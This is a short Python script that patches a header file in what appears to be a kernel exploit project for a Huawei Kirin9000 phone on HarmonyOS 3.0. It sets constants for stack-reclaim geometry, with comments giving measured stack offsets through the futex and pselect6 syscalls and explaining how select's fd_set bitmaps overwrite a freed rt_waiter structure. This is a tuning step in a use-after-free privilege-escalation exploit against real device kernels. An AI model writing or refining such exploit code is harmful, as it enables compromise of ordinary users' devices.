p = r'E:\Kirin9000-43499\work\nop-an00-exploit\src\targets\nop-an00-HOS3.0\target.h'
s = open(p, encoding='utf-8').read()
s = s.replace("""#ifndef SLIDE_PSELECT_WORD_SHIFT
#define SLIDE_PSELECT_WORD_SHIFT 0
#endif""",
"""/* Stack-reclaim geometry, measured from the shipped Image:
 *   el0_svc_common sp                        = S
 *   __arm64_sys_futex   (sub sp,#0x90)
 *   do_futex            (stp -0x60, sub #0x1d0) -> rt_waiter = x29-0xe0 = S-0x1d0
 *   __arm64_sys_pselect6(sub sp,#0x90)
 *   core_sys_select     (sub sp,#0x1d0)         -> stack_fds = sp+0x60  = S-0x200
 * so the fd_set bitmaps start 0x30 bytes *below* the freed waiter:
 * 6 extra words of preamble, and the three sets (3*40 = 0x78 bytes) cover
 * waiter bytes 0x00..0x47 - everything except prio/deadline, which keep the
 * values the real waiter left there. */
#ifndef SLIDE_PSELECT_WORD_SHIFT
#define SLIDE_PSELECT_WORD_SHIFT 6
#endif
#define PSELECT_FDSET_WAITER_DELTA 0x30""")
open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('target.h pselect geometry set (shift 6, delta 0x30)')
